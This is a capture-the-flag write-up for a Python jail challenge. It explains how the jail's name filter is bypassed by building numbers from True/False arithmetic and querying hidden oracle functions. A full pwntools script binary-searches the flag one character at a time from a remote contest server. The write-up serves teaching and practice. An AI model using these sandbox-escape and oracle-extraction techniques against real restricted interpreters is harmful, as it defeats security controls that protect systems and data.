# Knight Squad Academy Jail - Writeup

**Category:** PWN
**Author:** NomanProdhan
**Hint:** "I don't like words but I love chars."

## TL;DR

Python jail escape where almost everything is blocked except `True`, `False`, and three secret Oracle functions (`L`, `Q`, `S`). Build numbers using boolean math, query the flag character-by-character, profit.

**Flag:** `KCTF{_n_o_w_o_r_d_s_c_h_a_r}`

---

## Initial Recon

Connecting to the server, we get a simple prompt:

```
== KSA Jail ==
>
```

Let's poke around and see what's allowed:

```python
> print
error: name not allowed: print

> 1+1
2

> "hello"
'hello'

> test
error: name not allowed: test
```

So we've got a Python jail that:
- Blocks most variable/function names
- Allows basic arithmetic
- Allows string literals

The hint says "I don't like words but I love chars" - interesting...

## Finding What Works

After a lot of trial and error, here's what I found:

**Allowed:**
- `True` and `False` (the only allowed names!)
- Numbers and arithmetic (`+`, `-`, `*`, `<<`, `>>`, `&`, `|`, `^`)
- String literals (including hex escapes like `"\x41"` for 'A')
- Comparisons (`==`, `<`, `>`)
- Boolean logic (`and`, `or`, `not`)
- Conditional expressions (`x if y else z`)

**Blocked:**
- Pretty much every other name (`print`, `open`, `eval`, `chr`, `ord`, etc.)
- Lists `[]`, tuples `()`, subscripts `[0]`
- Lambdas, comprehensions, loops
- Attribute access (`.method()`)
- String concatenation with `+`

## The Breakthrough - Finding the Oracle

Since the hint mentioned "chars", I tried calling single-letter functions:

```python
> a(True)
error: name not allowed: a

> L(True)
error: Oracle.L() takes 1 positional argument but 2 were given

> Q(True)
error: Oracle.Q() missing 1 required positional argument: 'x'

> S(True)
error: S(...) expects a string
```

Three secret Oracle functions: `L`, `Q`, and `S`!

## Understanding the Oracle

After some experimentation:

```python
> L()
28

> S("flag")
'Nope.'

> S("test")
'Nope.'
```

- `L()` returns **28** - that's the flag length!
- `S(string)` checks if the string is the flag

Now for `Q()`:

```python
> Q()
error: Oracle.Q() missing 2 required positional arguments: 'i' and 'x'
```

It takes two arguments: `i` (index) and `x` (some value). Let's test:

```python
> Q(0, "K")
error: Q(i, x) expects ints
```

Both arguments need to be integers! So `x` must be an ASCII code.

## The Problem: Building Numbers

Here's the catch - we can only use `True` and `False` as names. But in Python, booleans are secretly integers:

```python
> True + True
2

> True + True + True
3

> True << True
2

> True << (True + True)
4
```

We can build any number using boolean arithmetic! For example:
- `0` = `False`
- `1` = `True`
- `2` = `True + True` or `True << True`
- `3` = `True + True + True`
- `64` = `True << (True+True+True+True+True+True)` (1 << 6)

## Testing the Q Function

The flag format is `KCTF{...}`, so position 0 should be 'K' (ASCII 75).

75 = 64 + 8 + 2 + 1, so:

```python
> Q(False, (True<<True+True+True+True+True+True)+(True<<True+True+True)+(True<<True)+True)
0
```

It returns `0`! Let's test other values:

```python
> Q(False, 65)  # 'A'
-1

> Q(False, 97)  # 'a'
1
```

The return values mean:
- `0` = flag[i] **equals** x
- `-1` = flag[i] is **greater than** x
- `1` = flag[i] is **less than** x

It's a comparison oracle! We can binary search for each character!

## The Exploit

Here's the game plan:
1. For each position 0-27, binary search to find the ASCII code
2. Convert ASCII codes to characters
3. Submit the flag with `S()`

One problem: expressions get long for bigger numbers. The server has a length limit:

```
error: expression too long
```

The fix? Use subtraction to build numbers more compactly:
- `27` = `32 - 5` = `(True<<5) - (True+True+True+True+True)`
- `125` = `128 - 3` = `(True<<7) - (True+True+True)`

## Final Script

```python
from pwn import *

def num_to_expr(n):
    """Convert integer to True/False expression"""
    if n == 0:
        return "False"
    if n == 1:
        return "True"

    # Try subtraction for compactness
    for power in range(1, 10):
        base = 1 << power
        if base >= n and base - n < power * 2:
            diff = base - n
            shift = "+".join(["True"] * power)
            sub = "+".join(["True"] * diff) if diff > 0 else ""
            if diff == 0:
                return f"(True<<{shift})"
            return f"(True<<{shift})-({sub})"

    # Fallback: build with bits
    parts = []
    for bit in range(20):
        if n & (1 << bit):
            if bit == 0:
                parts.append("True")
            else:
                shift = "+".join(["True"] * bit)
                parts.append(f"(True<<{shift})")
    return "+".join(parts)

def query(r, pos, char_code):
    expr = f"Q({num_to_expr(pos)},{num_to_expr(char_code)})"
    r.sendline(expr.encode())
    result = r.recvuntil(b'> ').decode().strip()
    return int(result.split('\n')[0])

def binary_search_char(r, pos):
    low, high = 32, 126
    while low < high:
        mid = (low + high) // 2
        result = query(r, pos, mid)
        if result == 0:
            return chr(mid)
        elif result < 0:  # flag[pos] > mid
            low = mid + 1
        else:  # flag[pos] < mid
            high = mid
    return chr(low) if query(r, pos, low) == 0 else '?'

r = remote('66.228.49.41', 1337)
r.recvuntil(b'> ')

# Get flag length
r.sendline(b'L()')
flag_len = int(r.recvuntil(b'> ').decode().strip().split('\n')[0])
print(f"Flag length: {flag_len}")

# Extract each character
flag = ""
for i in range(flag_len):
    c = binary_search_char(r, i)
    flag += c
    print(f"[{i}] {c} -> {flag}")

print(f"\nFlag: {flag}")

# Verify
r.sendline(f'S("{flag}")'.encode())
print(r.recvuntil(b'> ').decode())
```

## Output

```
Flag length: 28
[0] K -> K
[1] C -> KC
[2] T -> KCT
[3] F -> KCTF
[4] { -> KCTF{
[5] _ -> KCTF{_
[6] n -> KCTF{_n
[7] _ -> KCTF{_n_
...
[26] r -> KCTF{_n_o_w_o_r_d_s_c_h_a_r
[27] } -> KCTF{_n_o_w_o_r_d_s_c_h_a_r}

Flag: KCTF{_n_o_w_o_r_d_s_c_h_a_r}
'Correct! 🎉'
```

## The Flag

**`KCTF{_n_o_w_o_r_d_s_c_h_a_r}`**

Reading it: `_n_o_w_o_r_d_s_c_h_a_r` = "no words char" with underscores between each letter.

This perfectly matches the hint: "I don't like words but I love chars" - the jail blocked all "words" (multi-character names) but loved single "chars" (the single-letter Oracle functions L, Q, S)!

## Key Takeaways

1. **Always enumerate** - Try single-letter function names when stuck
2. **Booleans are integers** - `True` and `False` can be used for arithmetic
3. **Oracles are powerful** - Even a simple comparison oracle lets you extract secrets
4. **Think compact** - When there's a length limit, subtraction (`128-3`) beats addition (`64+32+16+8+4+1`)

Fun challenge that required both creativity and methodical exploitation!
